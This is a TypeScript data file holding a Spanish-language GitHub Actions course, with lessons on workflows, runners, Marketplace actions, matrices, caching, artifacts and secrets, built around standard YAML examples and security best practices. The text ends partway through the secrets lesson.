import type { Track } from "../types";

const track: Track = {
  slug: "github-actions",
  title: "GitHub Actions de cero a producción",
  description:
    "Construye pipelines de CI/CD con GitHub Actions: workflows, matrices, caché, secretos, despliegues con OIDC, workflows reutilizables y seguridad.",
  kind: "tecnologia",
  icon: "⚙️",
  skillIds: ["github-actions"],
  lessons: [
    // ───────────────────────────── FUNDAMENTOS ─────────────────────────────
    {
      slug: "github-actions-workflows-y-eventos",
      title: "Qué es GitHub Actions: workflows, eventos y tu primer CI",
      summary:
        "Entiende el modelo de GitHub Actions: workflows en YAML, eventos que los disparan, filtros de ramas y rutas, y escribe tu primer pipeline de CI.",
      skillId: "github-actions",
      level: "principiante",
      module: "Fundamentos",
      minutes: 16,
      blocks: [
        {
          type: "p",
          text: "GitHub Actions es la plataforma de automatización integrada en GitHub. Con ella ejecutas tests en cada pull request, publicas paquetes al crear un tag, despliegas a producción o incluso etiquetas issues automáticamente. Todo se describe como código, en archivos YAML versionados junto a tu proyecto, así que la automatización se revisa en PRs como cualquier otro cambio.",
        },
        { type: "h2", text: "El modelo: workflow, evento, job, step" },
        {
          type: "list",
          items: [
            "**Workflow**: un archivo `.yml` dentro de `.github/workflows/`. Un repositorio puede tener muchos.",
            "**Evento**: lo que dispara el workflow, declarado en la clave `on` (un push, un PR, un horario, una ejecución manual...).",
            "**Job**: un conjunto de pasos que se ejecuta en un **runner** (una máquina virtual o contenedor). Los jobs corren en paralelo salvo que declares dependencias.",
            "**Step**: cada paso de un job; ejecuta un comando de shell (`run`) o una **acción** reutilizable (`uses`).",
          ],
        },
        {
          type: "code",
          lang: "yaml",
          code: `# .github/workflows/ci.yml
name: CI

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm test`,
          caption: "Un CI mínimo y correcto para un proyecto Node.",
        },
        {
          type: "p",
          text: "Al hacer push de este archivo, GitHub lo detecta y, en el siguiente push a `main` o en cada PR, crea una **ejecución** (run) visible en la pestaña Actions, con los logs de cada paso. Si un paso devuelve un código distinto de cero, el job falla y el check aparece en rojo en el PR.",
        },
        {
          type: "p",
          text: "Hay un detalle importante sobre **qué versión del workflow se ejecuta**: para `push` y `pull_request` se usa el archivo tal como está en el commit que disparó el evento (en un PR, el commit de merge de prueba con la rama base). Para `schedule` y `workflow_dispatch`, el de la rama por defecto o la elegida. Por eso puedes modificar el CI en un PR y ver su efecto en ese mismo PR antes de integrarlo.",
        },
        { type: "h2", text: "Dónde encaja frente a otras herramientas" },
        {
          type: "p",
          text: "GitHub Actions compite con GitLab CI, CircleCI, Jenkins o Buildkite. Su gran ventaja es la integración: los checks, los entornos, los permisos del token y los eventos del repositorio (issues, releases, comentarios) están en el mismo sitio. Su inconveniente es el acoplamiento a GitHub. Una buena práctica para mitigarlo es mantener la lógica en scripts del proyecto (`npm run ci`, `make test`) y usar el YAML solo para orquestar: así puedes reproducir el CI en local y migrar con menos dolor.",
        },
        { type: "h2", text: "Eventos más usados" },
        {
          type: "list",
          items: [
            "`push` y `pull_request`: el corazón del CI. Por defecto `pull_request` reacciona a `opened`, `synchronize` y `reopened`.",
            "`workflow_dispatch`: botón de ejecución manual, con `inputs` opcionales.",
            "`schedule`: ejecución periódica con sintaxis cron, siempre en UTC y sobre la rama por defecto.",
            "`release`, `push` de tags (`tags: ['v*']`): publicación de versiones.",
            "`workflow_call`: convierte el workflow en reutilizable (lo verás más adelante).",
            "`merge_group`: necesario si usas merge queue, para que los checks corran sobre el grupo.",
          ],
        },
        {
          type: "code",
          lang: "yaml",
          code: `on:
  push:
    branches: [main, "release/**"]
    paths-ignore: ["docs/**", "**.md"]
  pull_request:
    types: [opened, synchronize, reopened, ready_for_review]
    paths: ["apps/api/**", "packages/**"]
  schedule:
    - cron: "17 3 * * 1-5"   # 03:17 UTC de lunes a viernes
  workflow_dispatch:
    inputs:
      entorno:
        type: choice
        options: [staging, produccion]
        default: staging`,
          caption: "Filtros de ramas, rutas y tipos de actividad.",
        },
        {
          type: "callout",
          tone: "warning",
          text: "Si usas filtros `paths` en un workflow cuyos checks son obligatorios, un PR que no toque esas rutas nunca generará el check y quedará bloqueado esperándolo. Soluciones habituales: un job que siempre corre y decide internamente, o detectar los cambios con una acción como `dorny/paths-filter`.",
        },
        { type: "h2", text: "YAML sin sorpresas" },
        {
          type: "p",
          text: "Los workflows son YAML, con sus trampas: la indentación importa, `on`, `yes` o `no` pueden interpretarse como booleanos en algunos parsers antiguos (GitHub los trata bien, pero tus herramientas quizá no), y versiones como `3.10` se leen como el número `3.1`. Pon entre comillas las versiones (`\"3.10\"`) y los crons. Instala la extensión oficial de GitHub Actions en tu editor y usa `actionlint` para detectar errores antes de hacer push.",
        },
        {
          type: "callout",
          tone: "tip",
          text: "Programa los `schedule` en minutos «raros» (como `17`) en lugar de en punto: a las horas exactas hay picos de carga y los runs pueden retrasarse o incluso descartarse. Y recuerda que los workflows programados se desactivan tras 60 días sin actividad en repositorios públicos.",
        },
      ],
      keyTakeaways: [
        "Un workflow es un YAML en .github/workflows con eventos (on), jobs y steps.",
        "Los jobs corren en paralelo en runners; los steps ejecutan run o uses de forma secuencial.",
        "Filtra eventos por ramas, rutas y tipos de actividad para no gastar minutos.",
        "Cuidado con paths en checks obligatorios: el check puede no aparecer nunca.",
        "Pon versiones y crons entre comillas y valida con actionlint.",
      ],
    },
    {
      slug: "github-actions-jobs-steps-y-runners",
      title: "Jobs, steps y runners: dependencias, outputs y condiciones",
      summary:
        "Encadena jobs con needs, pasa datos con outputs, usa condiciones if, contextos y expresiones, y elige entre runners alojados y self-hosted.",
      skillId: "github-actions",
      level: "principiante",
      module: "Fundamentos",
      minutes: 18,
      blocks: [
        {
          type: "p",
          text: "Un workflow real casi nunca es un único job. Normalmente tienes lint y tests en paralelo, un build que depende de ambos y un despliegue al final. En esta lección aprenderás a orquestar jobs, a mover información entre ellos y a controlar dónde y cuándo se ejecuta cada cosa.",
        },
        { type: "h2", text: "Dependencias con needs" },
        {
          type: "p",
          text: "Cada job corre en un runner **nuevo y aislado**: no comparte disco ni variables con los demás. `needs` declara dependencias y forma un grafo; si un job del que dependes falla, los siguientes se omiten salvo que uses una condición como `if: always()`.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm ci && npm run lint
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm ci && npm test
  build:
    needs: [lint, test]
    runs-on: ubuntu-latest
    outputs:
      version: \${{ steps.meta.outputs.version }}
    steps:
      - uses: actions/checkout@v4
      - id: meta
        run: echo "version=$(node -p "require('./package.json').version")" >> "$GITHUB_OUTPUT"
      - run: npm ci && npm run build
  anunciar:
    needs: build
    runs-on: ubuntu-latest
    steps:
      - run: echo "Construida la versión \${{ needs.build.outputs.version }}"`,
          caption: "lint y test en paralelo; build espera a ambos y publica un output.",
        },
        { type: "h2", text: "Steps: run, shell y archivos especiales" },
        {
          type: "p",
          text: "Los steps de un mismo job comparten el sistema de archivos y se ejecutan en orden. En Linux, `run` usa `bash -e` por defecto (con `shell: bash` explícito añade `-o pipefail`). Para comunicarte con el runner escribes en archivos especiales:",
        },
        {
          type: "list",
          items: [
            "`$GITHUB_OUTPUT`: outputs del step (`clave=valor`), legibles con `steps.<id>.outputs.clave`.",
            "`$GITHUB_ENV`: variables de entorno para los steps siguientes.",
            "`$GITHUB_PATH`: añade directorios al `PATH`.",
            "`$GITHUB_STEP_SUMMARY`: Markdown que aparece en el resumen del run, ideal para reportes.",
          ],
        },
        { type: "h2", text: "Expresiones, contextos y condiciones" },
        {
          type: "p",
          text: "Con la sintaxis `${{ ... }}` accedes a **contextos** como `github` (evento, ref, actor), `env`, `vars`, `secrets`, `matrix`, `needs`, `steps` o `runner`, y usas funciones como `contains()`, `startsWith()`, `format()`, `toJSON()` o `hashFiles()`. En `if` puedes omitir las llaves.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `    steps:
      - name: Solo en main
        if: github.ref == 'refs/heads/main' && github.event_name == 'push'
        run: ./scripts/publicar.sh
      - name: Notificar fallo
        if: failure()
        run: ./scripts/avisar.sh "\${{ github.workflow }} falló en \${{ github.sha }}"
      - name: Ignorar PRs en borrador
        if: \${{ !github.event.pull_request.draft }}
        run: npm run e2e`,
        },
        {
          type: "callout",
          tone: "info",
          text: "Las funciones de estado son `success()` (por defecto), `failure()`, `cancelled()` y `always()`. Prefiere `!cancelled()` a `always()` para pasos de limpieza o reporte: así no corren cuando alguien cancela el run a propósito.",
        },
        {
          type: "p",
          text: "Dos trampas habituales con las expresiones: los valores de `inputs` y outputs son **cadenas**, así que `'false'` es verdadero en un `if` si no lo comparas explícitamente (`if: inputs.publicar == 'true'`), y una condición `if` que contiene un operador al inicio, como `!`, debe ir entre `${{ }}` porque YAML interpreta `!` como una etiqueta. Si tienes dudas, escribe la condición completa entre llaves.",
        },
        {
          type: "p",
          text: "También puedes ejecutar un job dentro de un **contenedor** con `container: node:22-bookworm` y levantar dependencias con `services` (por ejemplo, un `postgres:17` para tests de integración). Los services se exponen por nombre de host cuando el job corre en contenedor, o por `localhost` con puertos mapeados si corre directamente en el runner.",
        },
        { type: "h2", text: "Runners: alojados, grandes y self-hosted" },
        {
          type: "list",
          items: [
            "**Alojados por GitHub**: `ubuntu-latest`, `windows-latest`, `macos-latest`, y variantes ARM como `ubuntu-24.04-arm`. Máquina limpia en cada job, sin mantenimiento.",
            "**Larger runners**: más CPU, RAM o GPU, IPs estáticas y redes privadas; se pagan por minuto.",
            "**Self-hosted**: tus propias máquinas, con `runs-on: [self-hosted, linux, x64]`. Útiles para hardware especial o acceso a redes internas, pero tú gestionas actualizaciones, aislamiento y limpieza.",
          ],
        },
        {
          type: "callout",
          tone: "warning",
          text: "Nunca uses runners self-hosted persistentes en repositorios públicos: cualquier PR de un fork podría ejecutar código en tu máquina. Si los necesitas, hazlos **efímeros** (un job por runner, por ejemplo con Actions Runner Controller en Kubernetes) y aíslalos de la red interna.",
        },
        {
          type: "p",
          text: "Las etiquetas `-latest` cambian de versión con el tiempo (por ejemplo, de Ubuntu 22.04 a 24.04). Si tu build depende de detalles del sistema, fija la versión (`ubuntu-24.04`) y actualízala de forma deliberada. Añade siempre `timeout-minutes` a tus jobs: el valor por defecto son 360 minutos, y un test colgado puede quemar horas de cómputo.",
        },
      ],
      keyTakeaways: [
        "Cada job corre en un runner limpio; needs crea dependencias y outputs pasa datos entre jobs.",
        "Usa $GITHUB_OUTPUT, $GITHUB_ENV y $GITHUB_STEP_SUMMARY para comunicarte con el runner.",
        "Las expresiones acceden a contextos como github, needs, matrix y secrets.",
        "Prefiere !cancelled() a always() en pasos de limpieza.",
        "Self-hosted en repos públicos solo efímeros y aislados; fija timeout-minutes siempre.",
      ],
    },
    {
      slug: "github-actions-acciones-del-marketplace",
      title: "Usar acciones del Marketplace con criterio",
      summary:
        "Aprende a usar acciones con uses, inputs y outputs, a elegirlas por confianza y mantenimiento, a fijar versiones y a actualizarlas con Dependabot.",
      skillId: "github-actions",
      level: "principiante",
      module: "Fundamentos",
      minutes: 15,
      blocks: [
        {
          type: "p",
          text: "Una **acción** es una unidad reutilizable de automatización: clonar el repositorio, instalar un lenguaje, subir un artefacto, autenticarse en la nube. El Marketplace de GitHub tiene miles. Usarlas ahorra mucho trabajo, pero cada acción es **código de terceros que corre con acceso a tu repositorio y a tus secretos**, así que elegirlas bien es una decisión de seguridad.",
        },
        { type: "h2", text: "Anatomía de un uses" },
        {
          type: "code",
          lang: "yaml",
          code: `steps:
  - uses: actions/checkout@v4                 # owner/repo@ref
    with:
      fetch-depth: 0                          # historia completa (para tags o changelog)
  - uses: actions/setup-python@v5
    id: py
    with:
      python-version: "3.13"
      cache: pip
  - run: echo "Python \${{ steps.py.outputs.python-version }}"
  - uses: ./.github/actions/preparar-entorno  # acción local del mismo repo
  - uses: docker://alpine:3.20                # imagen de contenedor directamente
    with:
      args: echo hola`,
        },
        {
          type: "p",
          text: "`with` pasa **inputs** (definidos en el `action.yml` de la acción) y los **outputs** se leen con `steps.<id>.outputs.<nombre>`. Lee siempre el README y el `action.yml` de una acción antes de usarla: ahí ves qué permisos necesita, qué inputs acepta y si es de tipo JavaScript, Docker o compuesta.",
        },
        { type: "h2", text: "Las acciones esenciales" },
        {
          type: "list",
          items: [
            "`actions/checkout`: clona el repositorio. Por defecto con `fetch-depth: 1` y guardando el token en la configuración de Git (`persist-credentials`).",
            "`actions/setup-node`, `setup-python`, `setup-java`, `setup-go`, `setup-dotnet`: instalan el lenguaje y ofrecen caché de dependencias integrada.",
            "`actions/cache`: caché genérica por clave.",
            "`actions/upload-artifact` y `download-artifact`: comparten archivos entre jobs o los conservan tras el run.",
            "`actions/github-script`: ejecuta JavaScript con un cliente autenticado de la API de GitHub.",
          ],
        },
        { type: "h2", text: "Cómo elegir una acción de terceros" },
        {
          type: "list",
          ordered: true,
          items: [
            "¿Quién la publica? Prefiere las oficiales (`actions/*`), las de proveedores verificados (`aws-actions`, `azure`, `google-github-actions`, `docker`) y proyectos con mantenimiento visible.",
            "¿Está activa? Mira la fecha del último release, issues abiertos y si usa un runtime de Node soportado (las acciones en Node 16 o anteriores ya no funcionan).",
            "¿Qué hace realmente? Una acción de 10 líneas de shell quizá sea mejor escribirla tú en un `run`.",
            "¿Qué permisos y secretos necesita? Dale solo lo mínimo.",
          ],
        },
        {
          type: "p",
          text: "Un ejemplo de buen criterio: para comentar en un PR no necesitas una acción de terceros con miles de líneas; `gh pr comment` con el `GITHUB_TOKEN` ya instalado en el runner lo hace en una línea, sin añadir dependencias a tu cadena de suministro. Cada `uses:` que eliminas es una cosa menos que auditar y actualizar.",
        },
        {
          type: "p",
          text: "Si una acción de terceros es crítica para ti y su mantenimiento te preocupa, otra opción es **hacer un fork** dentro de tu organización, revisarla y usar tu copia. Así controlas exactamente qué código se ejecuta, a cambio de tener que incorporar tú las actualizaciones de seguridad del original.",
        },
        { type: "h2", text: "Fijar versiones: tags frente a SHA" },
        {
          type: "p",
          text: "`@v4` es un tag **mutable**: el autor (o alguien que comprometa su cuenta) puede moverlo a otro código. Es cómodo y razonable para acciones oficiales, pero para terceros la práctica recomendada es fijar el **SHA completo del commit**, que es inmutable, dejando la versión en un comentario. En 2025 el compromiso de `tj-actions/changed-files`, cuyos tags se movieron a código malicioso que volcaba secretos en los logs, demostró por qué importa.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `steps:
  # SHA completo (40 caracteres) + comentario con la versión legible
  - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
  # Para terceros, copia el SHA del release desde su página y verifícalo
  - uses: dorny/paths-filter@<sha-de-40-caracteres> # v3
    id: cambios
    with:
      filters: |
        api:
          - 'apps/api/**'`,
        },
        {
          type: "callout",
          tone: "tip",
          text: "Fijar a SHA no significa quedarse congelado: Dependabot entiende los SHA con comentario de versión y abre PRs de actualización. Las organizaciones pueden además exigir SHA completos y restringir qué acciones se permiten desde la configuración de Actions.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    schedule:
      interval: weekly
    groups:
      acciones:
        patterns: ["*"]`,
          caption: "Dependabot mantiene al día las acciones de todos tus workflows.",
        },
        {
          type: "callout",
          tone: "warning",
          text: "Nunca uses una rama como referencia (`@main` o `@master`) en producción: cada ejecución puede traer código distinto, sin revisión y sin forma de reproducir un run anterior.",
        },
      ],
      keyTakeaways: [
        "Una acción se usa con uses, recibe inputs con with y expone outputs vía steps.<id>.outputs.",
        "Cada acción es código de terceros con acceso a tu repo: elígela por autor, mantenimiento y alcance.",
        "Los tags son mutables; fija acciones de terceros al SHA completo con un comentario de versión.",
        "Dependabot actualiza acciones, también las fijadas por SHA.",
        "Nunca referencies ramas como @main en workflows de producción.",
      ],
    },
    // ───────────────────────────── INTERMEDIO ─────────────────────────────
    {
      slug: "github-actions-matrices",
      title: "Matrices: prueba en varias versiones y sistemas a la vez",
      summary:
        "Usa strategy.matrix para probar en varias versiones y sistemas, con include, exclude, fail-fast, max-parallel y matrices dinámicas.",
      skillId: "github-actions",
      level: "intermedio",
      module: "Intermedio",
      minutes: 15,
      blocks: [
        {
          type: "p",
          text: "Si publicas una librería que soporta Node 20, 22 y 24 en Linux, Windows y macOS, tienes nueve combinaciones que probar. Escribir nueve jobs sería absurdo. La **estrategia de matriz** genera un job por cada combinación de valores a partir de una sola definición.",
        },
        { type: "h2", text: "Una matriz básica" },
        {
          type: "code",
          lang: "yaml",
          code: `jobs:
  test:
    name: test (\${{ matrix.os }}, node \${{ matrix.node }})
    runs-on: \${{ matrix.os }}
    timeout-minutes: 15
    strategy:
      fail-fast: false
      max-parallel: 6
      matrix:
        os: [ubuntu-latest, windows-latest, macos-latest]
        node: [20, 22, 24]
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: \${{ matrix.node }}
          cache: npm
      - run: npm ci
      - run: npm test`,
          caption: "3 sistemas × 3 versiones = 9 jobs en paralelo.",
        },
        {
          type: "p",
          text: "Cada clave de `matrix` es una dimensión y el producto cartesiano define los jobs. Dentro del job accedes a los valores con `matrix.<clave>`. Un nombre explícito con los valores hace que los checks del PR sean legibles.",
        },
        { type: "h2", text: "fail-fast y max-parallel" },
        {
          type: "list",
          items: [
            "`fail-fast` (por defecto `true`): si un job de la matriz falla, GitHub cancela los demás. Ahorra minutos, pero oculta si el fallo es general o solo en una combinación. Para diagnosticar compatibilidad suele convenir `false`.",
            "`max-parallel`: limita cuántos jobs corren a la vez; útil si los tests golpean un servicio externo con límites de uso.",
            "`continue-on-error: \${{ matrix.experimental }}`: permite que combinaciones experimentales (por ejemplo, una versión beta) fallen sin marcar el run como fallido.",
          ],
        },
        { type: "h2", text: "include y exclude" },
        {
          type: "code",
          lang: "yaml",
          code: `    strategy:
      matrix:
        os: [ubuntu-latest, windows-latest]
        node: [20, 22, 24]
        exclude:
          - os: windows-latest
            node: 20               # quita una combinación
        include:
          - os: ubuntu-latest
            node: 22
            cobertura: true        # añade una variable a una combinación existente
          - os: ubuntu-24.04-arm
            node: 24               # añade una combinación nueva
            experimental: true`,
        },
        {
          type: "p",
          text: "`exclude` elimina combinaciones del producto. `include` hace dos cosas según el caso: si sus valores coinciden con una combinación existente, le **añade** claves extra (como `cobertura`); si no coincide con ninguna, **crea** un job nuevo. Así puedes, por ejemplo, subir cobertura solo desde un job con `if: matrix.cobertura`.",
        },
        {
          type: "p",
          text: "Las matrices no son solo para versiones de lenguaje. Se usan para probar contra varias versiones de una base de datos (como valor de la imagen de un `service`), para compilar binarios para varias arquitecturas o para desplegar la misma aplicación en varias regiones. La regla para decidir si una dimensión merece estar en la matriz es simple: ¿un fallo en esa combinación te daría información que no obtendrías de las otras?",
        },
        {
          type: "callout",
          tone: "info",
          text: "Una matriz puede generar como máximo 256 jobs por run. Si te acercas a ese número, probablemente estás probando combinaciones que no aportan información: elige la versión mínima soportada, la actual y la próxima, y un solo sistema salvo que tengas código específico de plataforma.",
        },
        { type: "h2", text: "Matrices dinámicas" },
        {
          type: "p",
          text: "A veces las combinaciones dependen del cambio: en un monorepo solo quieres probar los paquetes modificados. Un primer job calcula la lista y la expone como JSON; el segundo la convierte con `fromJSON`.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `jobs:
  detectar:
    runs-on: ubuntu-latest
    outputs:
      paquetes: \${{ steps.lista.outputs.paquetes }}
    steps:
      - uses: actions/checkout@v4
        with:
          fetch-depth: 0
      - id: lista
        run: |
          cambios=$(git diff --name-only origin/main...HEAD | awk -F/ '/^packages\\//{print $2}' | sort -u | jq -R . | jq -sc .)
          echo "paquetes=$cambios" >> "$GITHUB_OUTPUT"
  test:
    needs: detectar
    if: needs.detectar.outputs.paquetes != '[]'
    runs-on: ubuntu-latest
    strategy:
      matrix:
        paquete: \${{ fromJSON(needs.detectar.outputs.paquetes) }}
    steps:
      - uses: actions/checkout@v4
      - run: npm ci && npm test --workspace=packages/\${{ matrix.paquete }}`,
          caption: "La matriz se construye en tiempo de ejecución a partir de los archivos cambiados.",
        },
        {
          type: "callout",
          tone: "warning",
          text: "Una matriz vacía hace fallar el job con un error, por eso la condición `!= '[]'`. Y si los jobs de la matriz son checks obligatorios, ten en cuenta que su nombre incluye los valores: cambiar la matriz cambia los nombres de los checks que exige la protección de rama. Un job final de resumen con `needs` que agregue el resultado es más estable como check obligatorio.",
        },
      ],
      keyTakeaways: [
        "strategy.matrix genera un job por cada combinación de valores.",
        "fail-fast: false muestra todas las combinaciones que fallan; max-parallel limita concurrencia.",
        "exclude quita combinaciones; include añade variables o combinaciones nuevas.",
        "Las matrices dinámicas se construyen con un output JSON y fromJSON.",
        "Usa un job de resumen como check obligatorio en lugar de cada combinación.",
      ],
    },
    {
      slug: "github-actions-cache-y-artefactos",
      title: "Caché y artefactos: pipelines rápidos y resultados que perduran",
      summary:
        "Acelera tus workflows con actions/cache y la caché de setup-*, diseña buenas claves y comparte resultados entre jobs con artefactos.",
      skillId: "github-actions",
      level: "intermedio",
      module: "Intermedio",
      minutes: 16,
      blocks: [
        {
          type: "p",
          text: "Cada job empieza en una máquina limpia, así que sin ayuda descargarías todas las dependencias en cada ejecución. Dos mecanismos resuelven problemas distintos: la **caché** reutiliza archivos entre runs para ir más rápido, y los **artefactos** guardan resultados de un run para otros jobs o para personas. Confundirlos es un error común.",
        },
        { type: "h2", text: "Caché integrada en setup-*" },
        {
          type: "p",
          text: "La forma más sencilla: las acciones `setup-node`, `setup-python`, `setup-java` o `setup-go` aceptan `cache:` y calculan la clave a partir del lockfile. Fíjate en que cachean la **caché del gestor de paquetes** (por ejemplo `~/.npm`), no `node_modules`; `npm ci` sigue instalando, pero sin descargar.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `- uses: actions/setup-node@v4
  with:
    node-version: 22
    cache: npm            # o pnpm / yarn
- run: npm ci
- uses: actions/setup-python@v5
  with:
    python-version: "3.13"
    cache: pip
    cache-dependency-path: requirements/*.txt`,
        },
        { type: "h2", text: "actions/cache: claves bien diseñadas" },
        {
          type: "code",
          lang: "yaml",
          code: `- uses: actions/cache@v4
  with:
    path: |
      ~/.cache/ms-playwright
      .turbo
    key: \${{ runner.os }}-build-\${{ hashFiles('**/package-lock.json') }}-\${{ github.sha }}
    restore-keys: |
      \${{ runner.os }}-build-\${{ hashFiles('**/package-lock.json') }}-
      \${{ runner.os }}-build-`,
          caption: "Clave exacta por commit y restore-keys como prefijos de respaldo.",
        },
        {
          type: "list",
          items: [
            "La **clave** identifica una entrada; las cachés son inmutables: si la clave ya existe, no se vuelve a guardar.",
            "`restore-keys` son prefijos que se prueban en orden si no hay coincidencia exacta; restauran la entrada más reciente que encaje.",
            "Incluye `runner.os` (y la arquitectura si usas ARM) para no mezclar binarios de plataformas distintas.",
            "`hashFiles()` sobre el lockfile hace que la caché se invalide cuando cambian las dependencias.",
          ],
        },
        {
          type: "p",
          text: "Un error frecuente es cachear `node_modules` directamente con una clave que no incluye la versión de Node ni el sistema: los módulos nativos compilados para otra plataforma fallan de forma extraña. Otro es usar una clave demasiado genérica, que nunca se invalida y restaura dependencias viejas. Comprueba el output `cache-hit` de la acción para decidir si saltar pasos, y revisa en la pestaña Caches del repositorio qué entradas existen y cuánto ocupan.",
        },
        {
          type: "callout",
          tone: "info",
          text: "Las cachés tienen **alcance por rama**: un run puede leer cachés de su rama y de la rama por defecto, pero no de ramas hermanas. Por eso conviene que `main` genere cachés con regularidad. Cada repositorio tiene un límite de almacenamiento (10 GB por defecto) y las entradas sin uso durante 7 días se eliminan.",
        },
        { type: "h2", text: "Artefactos: pasar resultados" },
        {
          type: "p",
          text: "Un **artefacto** es un conjunto de archivos subido al run: el build que desplegará otro job, un informe de cobertura, capturas de tests E2E fallidos. Se descargan desde la interfaz o con `download-artifact`, y caducan según `retention-days` (90 días como máximo por defecto).",
        },
        {
          type: "code",
          lang: "yaml",
          code: `jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm ci && npm run build
      - uses: actions/upload-artifact@v4
        with:
          name: web-dist
          path: dist/
          retention-days: 7
          if-no-files-found: error
  e2e:
    needs: build
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/download-artifact@v4
        with:
          name: web-dist
          path: dist/
      - run: npm ci && npx playwright test
      - uses: actions/upload-artifact@v4
        if: failure()
        with:
          name: playwright-report
          path: playwright-report/`,
          caption: "Construye una vez, prueba y despliega exactamente el mismo artefacto.",
        },
        {
          type: "p",
          text: "Desde la versión 4 de las acciones de artefactos, los nombres son **inmutables dentro de un run**: dos jobs de una matriz no pueden subir al mismo nombre. Usa nombres con los valores de la matriz (`cobertura-\${{ matrix.node }}`) y luego `download-artifact` con `pattern` y `merge-multiple: true` para juntarlos.",
        },
        {
          type: "callout",
          tone: "warning",
          text: "No guardes secretos en cachés ni artefactos: cualquiera con permiso de lectura del repositorio puede descargar artefactos, y una caché envenenada desde una rama puede afectar a otras ejecuciones. Para resultados que deben conservarse a largo plazo (releases), publícalos en un registro de paquetes o en un release, no como artefacto.",
        },
        { type: "h2", text: "Caché o artefacto" },
        {
          type: "list",
          items: [
            "¿Acelerar instalaciones o builds incrementales entre runs? **Caché**. Puede fallar o no existir y el job debe funcionar igual.",
            "¿Pasar el resultado de un job a otro del mismo run, o guardarlo para revisarlo? **Artefacto**. Si no está, es un error.",
          ],
        },
      ],
      keyTakeaways: [
        "La caché acelera entre runs; los artefactos comparten resultados dentro de un run o con personas.",
        "La caché de setup-* es la opción más simple y usa el lockfile como clave.",
        "Diseña claves con runner.os y hashFiles, y usa restore-keys como respaldo.",
        "Las cachés tienen alcance por rama y caducan tras 7 días sin uso.",
        "Construye una vez, sube el artefacto y despliega exactamente ese build.",
      ],
    },
    {
      slug: "github-actions-secretos-y-variables",
      title: "Secretos y variables: configuración sin filtraciones",
      summary:
        "Gestiona secretos y variables por repositorio, entorno y organización, usa GITHUB_TOKEN con mínimos permisos y evita filtrar credenciales.",
      skillId: "github-actions",
      level: "intermedio",
      module: "Intermedio",
      minutes: 16,
      blocks: [
        {
          type: "p",
          text: "Tus workflows necesitan configuración: la URL de staging, la región de la nube, un token para publicar paquetes. GitHub separa los valores en **variables** (configuración no sensible, visible en logs) y **secretos** (cifrados, enmascarados en los logs). Elegir bien dónde vive cada cosa, y con qué alcance, es la base de un pipeline seguro.",
        },
        { type: "h2", text: "Niveles y precedencia" },
        {
          type: "list",
          items: [
            "**Organización**: compartidos por varios repositorios, con políticas de acceso (todos, privados o una lista).",
            "**Repositorio**: disponibles para todos los workflows del repo.",
            "**Entorno**: solo para jobs que declaran ese `environment`, y pueden protegerse con aprobaciones. Es el nivel adecuado para credenciales de producción.",
          ],
        },
        {
          type: "p",
          text: "Si el mismo nombre existe en varios niveles, gana el más específico: entorno, luego repositorio, luego organización. Se leen con los contextos `secrets.NOMBRE` y `vars.NOMBRE`.",
        },
        {
          type: "p",
          text: "Los secretos se crean desde la interfaz o con la CLI: `gh secret set NPM_TOKEN --env produccion` y `gh variable set AWS_REGION --body eu-west-1`. Cada secreto puede ocupar como máximo 48 KB; si necesitas un archivo grande (un certificado, por ejemplo), cífralo en el repositorio y guarda solo la clave como secreto. Y recuerda que un secreto vacío o inexistente se evalúa como cadena vacía, sin error: valida al inicio del job que las credenciales necesarias están presentes.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `jobs:
  publicar:
    runs-on: ubuntu-latest
    environment: produccion
    permissions:
      contents: read
    env:
      REGION: \${{ vars.AWS_REGION }}
    steps:
      - uses: actions/checkout@v4
      - name: Publicar
        env:
          NPM_TOKEN: \${{ secrets.NPM_TOKEN }}   # solo en el step que lo necesita
        run: |
          echo "//registry.npmjs.org/:_authToken=\${NPM_TOKEN}" > ~/.npmrc
          npm publish --provenance --access public`,
          caption: "El secreto entra como variable de entorno del step, nunca interpolado en el script.",
        },
        { type: "h2", text: "GITHUB_TOKEN y permisos" },
        {
          type: "p",
          text: "Cada run recibe automáticamente un `GITHUB_TOKEN` que caduca al terminar el job y solo tiene acceso al repositorio actual. Sus permisos se controlan con la clave `permissions`, a nivel de workflow o de job. La práctica recomendada es empezar con `permissions: {}` o `contents: read` y otorgar más solo donde haga falta.",
        },
        {
          type: "code",
          lang: "yaml",
          code: `permissions:
  contents: read          # por defecto para todo el workflow

jobs:
  etiquetar:
    runs-on: ubuntu-latest
    permissions:
      pull-requests: write  # solo este job puede comentar o etiquetar PRs
    steps:
      - run: gh pr edit "$PR" --add-label revisado
        env:
          GH_TOKEN: \${{ github.token }}
          PR: \${{ github.event.pull_request.number }}`,
        },
        {
          type: "callout",
          tone: "info",
          text: "Cuando declaras `permissions`, todo lo que no listes queda en `none`. Los eventos desencadenados con `GITHUB_TOKEN` (por ejemplo, un push hecho por el workflow) no lanzan otros workflows, para evitar bucles; si lo necesitas, usa un GitHub App token de alcance mínimo.",
        },
        { type: "h2", text: "Cómo se filtran los secretos (y cómo evitarlo)" },
        {
          type: "p",
          text: "GitHub enmascara en los logs los valores exactos de los secretos, pero el enmascarado es un parche, no una garantía. Un secreto transformado (codificado en base64, partido, impreso carácter a carácter) no se reconoce. Las vías de fuga más comunes:",
        },
        {
          type: "list",
          items: [
            "Imprimirlo con `echo` o con modos de depuración como `set -x` o `curl -v`.",
            "Guardarlo en artefactos, cachés o imágenes de contenedor.",
